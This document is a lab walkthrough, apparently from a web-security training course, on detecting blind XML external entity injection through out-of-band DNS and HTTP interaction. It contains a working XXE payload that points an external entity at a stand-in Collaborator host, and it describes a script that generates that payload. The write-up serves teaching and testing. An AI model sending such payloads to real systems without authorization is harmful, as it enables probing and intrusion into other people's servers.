# Blind XXE with out-of-band interaction

## Lab Information
- Vulnerability section: XML external entity (XXE) injection
- Difficulty: Practitioner

## 1. Lab Objective

Detect blind XXE by causing the parser to make a DNS lookup and HTTP request to a controlled interaction domain.

## 2. Vulnerability Explanation

The stock-check parser processes external entities but does not reflect their values in the response. An external entity can still cause a server-side lookup, so an out-of-band interaction confirms that the parser resolved attacker-controlled external data.

## 3. Solution Walkthrough

1. Intercept the stock-check XML request and identify the value that can reference an entity.

   ![Blind stock-check request](img/1.png)

2. Define an external entity using a controlled interaction hostname, then reference it from the product value:

   ```xml
   <!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN"> ]>
   <stockCheck><productId>&xxe;</productId></stockCheck>
   ```

   ![Out-of-band entity payload](img/2.png)

3. Poll the interaction client. DNS and HTTP events indicate that the application resolved the external entity even though the response does not display its value.

   ![Observed out-of-band interaction](img/3.png)

## 4. Python Script

`exploit.py` prints the lab-specific XML body. It accepts a required `interaction_host` argument and an optional `--product-id` argument. The generated body defines an external entity pointing to the supplied interaction host and references it in the stock-check request.

## Supporting Files

- `exploit.py` formats the out-of-band detection payload.
- `img/` contains the walkthrough screenshots embedded above.
